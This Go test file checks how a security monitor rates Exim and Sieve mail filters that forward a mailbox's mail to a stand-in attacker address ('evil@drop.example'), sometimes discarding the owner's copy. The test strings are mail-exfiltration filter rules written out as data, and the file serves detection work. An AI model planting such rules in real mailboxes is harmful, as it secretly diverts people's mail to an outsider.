package checks

import (
	"strings"
	"testing"
	"time"

	"github.com/pidginhost/csm/internal/alert"
)

const (
	copyKept    = "kept"
	copyPartial = "kept in part"
	copyLost    = "lost"
)

func judgedCopy(t *testing.T, rules []filterRule, script string) string {
	t.Helper()
	mb := filterMailbox{localPart: "bob", domain: "example.com", home: "/home/u"}
	pending := mailFilterPendings("/home/u/etc/example.com/bob/filter", mb, rules, map[string]bool{"example.com": true}, nil, true, mailFilterMechanismExim)
	applyMailFilterCorroboration(pending)
	for _, p := range pending {
		if p.dest != "evil@drop.example" {
			continue
		}
		switch {
		case p.finding.Severity == alert.Critical:
			return copyLost
		case strings.Contains(p.finding.Message, "another rule can keep some mail out"):
			return copyPartial
		}
		return copyKept
	}
	t.Fatalf("%s: forward not reported: %+v", script, pending)
	return ""
}

// The other commands and rules of a filter decide whether the owner still gets
// the mail that is forwarded. The wanted column follows exim -bf, except that
// a condition CSM cannot tell apart from "always" counts as always. A rule that
// discards other mail only is named in the finding.
func TestEximForwardCopyDependsOnTheWholeFilter(t *testing.T) {
	const (
		fwd  = "unseen deliver evil@drop.example "
		x    = "$h_subject: contains x"
		own  = "save $home/mail/example.com/bob/ "
		ifX  = "if " + x + " then "
		drop = "save /dev/null "
	)
	for script, want := range map[string]string{
		fwd + "if $h_X-Spam-Flag: is YES then " + drop + "endif":                              copyPartial,
		fwd + "if error_message then " + drop + "endif":                                       copyPartial,
		fwd + "if not error_message then " + drop + "endif":                                   copyLost,
		fwd + "if $h_subject: contains spam then seen finish endif":                           copyPartial,
		fwd + ifX + `fail text "no such user" endif`:                                          copyPartial,
		fwd + ifX + "save $home/mail/example.com/other/ endif":                                copyPartial,
		fwd + ifX + own + "endif":                                                             copyKept,
		fwd + ifX + "finish endif " + own:                                                     copyKept,
		ifX + fwd + "else seen finish endif":                                                  copyPartial,
		ifX + fwd + "elif $h_to: contains y then " + drop + "endif":                           copyPartial,
		ifX + fwd + "endif if $h_subject: contains spam then " + drop + "endif":               copyPartial,
		ifX + drop + "finish endif " + fwd:                                                    copyPartial,
		ifX + fwd + "finish endif " + ifX + drop + "endif":                                    copyPartial,
		ifX + fwd + own + "endif " + ifX + "seen finish endif":                                copyPartial,
		"if not first_delivery and error_message then finish endif " + fwd + own:              copyKept,
		fwd + "seen finish " + own:                                                            copyLost,
		fwd + ifX + "seen finish endif " + own:                                                copyLost,
		ifX + "deliver evil@drop.example endif if $h_to: contains y then finish endif " + own: copyLost,
		ifX + fwd + "endif " + ifX + "seen finish endif":                                      copyLost,
		ifX + fwd + "endif " + ifX + drop + "endif":                                           copyLost,
		ifX + drop + "endif " + ifX + fwd + "endif":                                           copyLost,
		ifX + fwd + `endif if "$h_subject:" contains "X" then ` + drop + "endif":              copyLost,
		"if " + x + " and $h_to: contains y then " + fwd + "endif " + ifX + drop + "endif":    copyLost,
		ifX + fwd + `if $h_from: contains "@" then seen finish endif endif`:                   copyLost,
		ifX + fwd + "endif seen finish":                                                       copyLost,
		fwd + "if 1 is 1 then " + drop + "endif":                                              copyLost,
		fwd + "if first_delivery then " + drop + "endif":                                      copyLost,
		fwd + "if $local_part is bob then " + drop + "endif":                                  copyLost,
		fwd + "if not $h_subject: is zz then " + drop + "endif":                               copyLost,
		fwd + ifX + own + "else " + drop + "endif":                                            copyLost,
		fwd + `fail text "no such user"`:                                                      copyLost,
		fwd + `defer text "later"`:                                                            copyLost,
		fwd + "freeze":                                                                        copyLost,
		fwd + own + `fail text "no such user"`:                                                copyKept,
	} {
		if got := judgedCopy(t, mustParseEximFilter(t, script), script); got != want {
			t.Errorf("%s: copy %s, want %s", script, got, want)
		}
	}
}

// The wanted column follows sieve-test.
func TestSieveForwardCopyDependsOnTheWholeScript(t *testing.T) {
	const (
		fwd = `redirect :copy "evil@drop.example"; `
		ifX = `if header :contains "Subject" "x" { `
	)
	for script, want := range map[string]string{
		fwd + `if header :contains "X-Spam-Flag" "YES" { discard; stop; }`:                                          copyPartial,
		`if true { ` + fwd + `} if allof (header :contains "from" "@", header :is "Subject" "ad") { discard; }`:     copyPartial,
		`if header :contains "X-Spam-Flag" "YES" { discard; stop; } ` + fwd:                                         copyPartial,
		fwd + `if header :contains "X-Spam-Flag" "YES" { fileinto "Junk"; stop; }`:                                  copyKept,
		ifX + fwd + `} else { discard; }`:                                                                           copyPartial,
		ifX + fwd + `stop; } ` + ifX + `discard; }`:                                                                 copyPartial,
		ifX + fwd + `keep; } ` + ifX + `discard; }`:                                                                 copyPartial,
		ifX + fwd + `} ` + ifX + `discard; }`:                                                                       copyLost,
		ifX + fwd + `} if header :contains "subject" "X" { discard; }`:                                              copyLost,
		`if allof (header :contains "Subject" "x", header :contains "To" "y") { ` + fwd + `} ` + ifX + `discard; }`: copyLost,
		ifX + fwd + `} discard;`:                                                                                    copyLost,
		fwd + `if not header :is "Subject" "zz" { discard; }`:                                                       copyLost,
		fwd + ifX + `keep; } else { discard; }`:                                                                     copyLost,
		// A Sieve script knows no Exim variables, so this names another mailbox.
		fwd + `redirect "$local_part@example.com";`: copyLost,
	} {
		rules, err := parseSieveFilter(script)
		if err != nil {
			t.Fatal(err)
		}
		if got := judgedCopy(t, rules, script); got != want {
			t.Errorf("%s: copy %s, want %s", script, got, want)
		}
	}
}

// Where such an address leads is not certain, so it cannot be compared across
// mailboxes, and the forward is not taken for the owner's own.
func TestForwardToAnAddressThatIsNotPlainStaysCritical(t *testing.T) {
	for script, want := range map[string]alert.Severity{
		`unseen deliver "evil@drop.example"`:         alert.Warning,
		`unseen deliver "Bob <evil@drop.example>"`:   alert.Warning,
		`unseen deliver "$local_part@drop.example"`:  alert.Warning,
		`unseen deliver "evil@drop.example (a)"`:     alert.Critical,
		`unseen deliver "x <evil@drop.example> (@y"`: alert.Critical,
	} {
		mb := filterMailbox{localPart: "bob", domain: "example.com", home: "/home/u"}
		pending := mailFilterPendings("/f", mb, mustParseEximFilter(t, script), nil, nil, true, mailFilterMechanismExim)
		applyMailFilterCorroboration(pending)
		if len(pending) != 1 || pending[0].finding.Severity != want {
			t.Errorf("%s: findings = %+v, want one %v", script, pending, want)
		}
	}
}

// Every forward is compared with every rule that discards mail. Out of budget,
// the copy is not proven.
func TestCopyOfManyForwardsFinishesWithinBudget(t *testing.T) {
	script := strings.Repeat("if $h_a: is b then unseen deliver evil@drop.example endif if $h_c: is d then seen finish endif ", 15000)
	rules := mustParseEximFilter(t, script)
	start := time.Now()
	if got := judgedCopy(t, rules, "many forwards"); got != copyLost || time.Since(start) > 5*time.Second {
		t.Fatalf("copy %s after %v", got, time.Since(start))
	}
}
